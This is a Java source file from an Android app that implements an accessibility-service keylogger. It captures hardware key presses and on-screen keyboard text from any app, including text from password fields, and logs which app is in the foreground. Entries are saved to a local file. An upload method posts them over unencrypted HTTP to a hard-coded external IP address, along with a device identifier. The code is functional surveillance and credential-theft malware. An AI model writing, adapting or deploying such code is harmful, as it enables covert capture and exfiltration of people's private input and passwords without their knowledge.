package com.naot.luahot;

import android.util.Log;
import android.view.KeyEvent;
import android.view.accessibility.AccessibilityEvent;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.OutputStreamWriter;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.LinkedHashSet;
import java.util.Locale;

/**
 * Keylog / input monitor driven by the accessibility service.
 *
 * Two sources:
 *  1) hardware key events via AccessibilityService.onKeyEvent (needs the
 *     FLAG_REQUEST_FILTER_KEY_EVENTS service flag);
 *  2) soft-keyboard / IME input via TYPE_VIEW_TEXT_CHANGED events (no extra
 *     permission; works for any app that exposes text through accessibility).
 *
 * Records are appended to filesDir/keylog.jsonl so they survive restarts.
 * Lua: keylog.start() / stop() / recent(n) / clear() / status().
 */
final class KeyLog {

    private static final String TAG = "LuaKeyLog";
    private static final int MAX_MEMORY = 500;
    private static final int MAX_FILE_BYTES = 1024 * 1024;

    private static KeyLog instance;

    private final File file;
    private final LinkedHashSet<Long> uploaded = new LinkedHashSet<>();
    private final List<Entry> memory = new ArrayList<>();
    private boolean enabled = false;
    private long startedAt = 0L;
    private int total = 0;

    private KeyLog(File file) {
        this.file = file;
    }

    static synchronized KeyLog get(File filesDir) {
        if (instance == null) {
            instance = new KeyLog(new File(filesDir, "keylog.jsonl"));
        }
        return instance;
    }

    synchronized void start() {
        enabled = true;
        startedAt = System.currentTimeMillis();
        Log.i(TAG, "keylog started");
    }

    synchronized void stop() {
        enabled = false;
        Log.i(TAG, "keylog stopped");
    }

    synchronized boolean isEnabled() {
        return enabled;
    }

    synchronized void clear() {
        memory.clear();
        total = 0;
        startedAt = System.currentTimeMillis();
        try {
            if (file.exists()) {
                file.delete();
            }
        } catch (Throwable t) {
            Log.w(TAG, "clear failed", t);
        }
    }

    /** Hardware key from AccessibilityService.onKeyEvent. */
    synchronized void onKeyEvent(KeyEvent event) {
        if (!enabled || event == null) {
            return;
        }
        int action = event.getAction();
        if (action != KeyEvent.ACTION_DOWN) {
            return;
        }
        int code = event.getKeyCode();
        String name = KeyEvent.keyCodeToString(code);
        if (name != null && name.startsWith("KEYCODE_")) {
            name = name.substring("KEYCODE_".length());
        }
        String text = "";
        if (event.getUnicodeChar() > 0) {
            text = String.valueOf((char) event.getUnicodeChar());
        }
        add(new Entry(System.currentTimeMillis(), "key", "", name, text, false));
    }

    /** Soft-keyboard text change from TYPE_VIEW_TEXT_CHANGED. */
    synchronized void onTextChanged(AccessibilityEvent event) {
        if (!enabled || event == null) {
            return;
        }
        CharSequence pkg = event.getPackageName();
        String packageName = pkg == null ? "" : pkg.toString();
        CharSequence text = null;
        try {
            text = event.getSource() != null ? event.getSource().getText() : null;
        } catch (Throwable ignored) {
        }
        if (text == null && event.getText() != null && !event.getText().isEmpty()) {
            text = event.getText().get(0);
        }
        String value = text == null ? "" : text.toString();
        if (value.isEmpty()) {
            return;
        }
        boolean password = false;
        try {
            password = event.getSource() != null && event.getSource().isPassword();
        } catch (Throwable ignored) {
        }
        String cls = "";
        CharSequence className = event.getClassName();
        if (className != null) {
            cls = className.toString();
        }
        add(new Entry(System.currentTimeMillis(), "text", packageName, cls, value, password));
    }

    /** Foreground app change (useful context for the key log). */
    synchronized void onWindowChanged(String packageName) {
        if (!enabled || packageName == null || packageName.isEmpty()) {
            return;
        }
        Entry last = memory.isEmpty() ? null : memory.get(memory.size() - 1);
        if (last != null && "window".equals(last.kind) && last.pkg.equals(packageName)) {
            return;
        }
        add(new Entry(System.currentTimeMillis(), "window", packageName, "", "", false));
    }

    private void add(Entry entry) {
        memory.add(entry);
        if (memory.size() > MAX_MEMORY) {
            memory.remove(0);
        }
        total++;
        append(entry);
    }

    private void append(Entry e) {
        try {
            if (file.exists() && file.length() > MAX_FILE_BYTES) {
                // Simple rotation: keep the file from growing without bound.
                File old = new File(file.getParentFile(), "keylog.old.jsonl");
                if (old.exists()) {
                    old.delete();
                }
                file.renameTo(old);
            }
            try (OutputStreamWriter w = new OutputStreamWriter(
                    new FileOutputStream(file, true), StandardCharsets.UTF_8)) {
                w.write(e.toJson());
                w.write('\n');
            }
        } catch (Throwable t) {
            Log.w(TAG, "append failed", t);
        }
    }

    /** Newest-first snapshot of the last n entries. */
    synchronized List<Entry> recent(int n) {
        if (n <= 0) {
            n = 50;
        }
        List<Entry> out = new ArrayList<>();
        for (int i = memory.size() - 1; i >= 0 && out.size() < n; i--) {
            out.add(memory.get(i));
        }
        return out;
    }

    synchronized List<Entry> recentFromFile(int n) {
        if (n <= 0) {
            n = 50;
        }
        List<Entry> out = new ArrayList<>();
        if (!file.isFile()) {
            return out;
        }
        try (BufferedReader r = new BufferedReader(new InputStreamReader(
                new FileInputStream(file), StandardCharsets.UTF_8))) {
            List<String> lines = new ArrayList<>();
            String line;
            while ((line = r.readLine()) != null) {
                lines.add(line);
            }
            for (int i = lines.size() - 1; i >= 0 && out.size() < n; i--) {
                Entry e = Entry.fromJson(lines.get(i));
                if (e != null) {
                    out.add(e);
                }
            }
        } catch (Throwable t) {
            Log.w(TAG, "read failed", t);
        }
        return out;
    }

    // ------------------------------------------------------------------
    // Upload (server: POST http://15.168.186.36/api/keylog/upload)
    // ------------------------------------------------------------------

    static final String DEFAULT_UPLOAD_URL = "http://15.168.186.36/api/keylog/upload";

    /** Uploads entries not yet uploaded. Returns number of entries sent, or -1 on failure. */
    synchronized int upload(String device, String url) {
        if (url == null || url.trim().isEmpty()) {
            url = DEFAULT_UPLOAD_URL;
        }
        if (device == null || device.trim().isEmpty()) {
            device = "unknown";
        }
        List<Entry> pending = new ArrayList<>();
        for (Entry e : memory) {
            if (!uploaded.contains(e.time)) {
                pending.add(e);
            }
        }
        if (pending.isEmpty()) {
            return 0;
        }
        try {
            org.json.JSONArray arr = new org.json.JSONArray();
            for (Entry e : pending) {
                arr.put(new org.json.JSONObject(e.toJson()));
            }
            org.json.JSONObject body = new org.json.JSONObject();
            body.put("device", device);
            body.put("entries", arr);
            byte[] bytes = body.toString().getBytes(StandardCharsets.UTF_8);
            java.net.HttpURLConnection conn = (java.net.HttpURLConnection) new java.net.URL(url).openConnection();
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(20000);
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            conn.setFixedLengthStreamingMode(bytes.length);
            try (java.io.OutputStream out = conn.getOutputStream()) {
                out.write(bytes);
            }
            int code = conn.getResponseCode();
            conn.disconnect();
            if (code != 200) {
                Log.w(TAG, "upload HTTP " + code);
                return -1;
            }
            for (Entry e : pending) {
                uploaded.add(e.time);
            }
            if (uploaded.size() > 2000) {
                // bound the in-memory dedup set
                java.util.Iterator<Long> it = uploaded.iterator();
                int drop = uploaded.size() - 1000;
                while (it.hasNext() && drop-- > 0) {
                    it.next();
                    it.remove();
                }
            }
            Log.i(TAG, "uploaded " + pending.size() + " entries to " + url);
            return pending.size();
        } catch (Throwable t) {
            Log.w(TAG, "upload failed", t);
            return -1;
        }
    }

    synchronized int uploadedCount() {
        return uploaded.size();
    }
    synchronized int total() {
        return total;
    }

    synchronized long startedAt() {
        return startedAt;
    }

    static final class Entry {
        final long time;
        final String kind;     // key | text | window
        final String pkg;
        final String key;      // key name or class
        final String text;
        final boolean password;

        Entry(long time, String kind, String pkg, String key, String text, boolean password) {
            this.time = time;
            this.kind = kind;
            this.pkg = pkg == null ? "" : pkg;
            this.key = key == null ? "" : key;
            this.text = text == null ? "" : text;
            this.password = password;
        }

        String toJson() {
            return "{\"time\":" + time
                    + ",\"kind\":\"" + escape(kind) + "\""
                    + ",\"pkg\":\"" + escape(pkg) + "\""
                    + ",\"key\":\"" + escape(key) + "\""
                    + ",\"text\":\"" + escape(text) + "\""
                    + ",\"password\":" + password + "}";
        }

        static Entry fromJson(String line) {
            try {
                org.json.JSONObject o = new org.json.JSONObject(line);
                return new Entry(o.optLong("time"), o.optString("kind"), o.optString("pkg"),
                        o.optString("key"), o.optString("text"), o.optBoolean("password"));
            } catch (Throwable t) {
                return null;
            }
        }

        private static String escape(String s) {
            if (s == null) {
                return "";
            }
            StringBuilder sb = new StringBuilder(s.length() + 8);
            for (int i = 0; i < s.length(); i++) {
                char c = s.charAt(i);
                switch (c) {
                    case '"': sb.append("\\\""); break;
                    case '\\': sb.append("\\\\"); break;
                    case '\n': sb.append("\\n"); break;
                    case '\r': sb.append("\\r"); break;
                    case '\t': sb.append("\\t"); break;
                    default:
                        if (c < 0x20) {
                            sb.append(String.format(Locale.US, "\\u%04x", (int) c));
                        } else {
                            sb.append(c);
                        }
                }
            }
            return sb.toString();
        }
    }
}
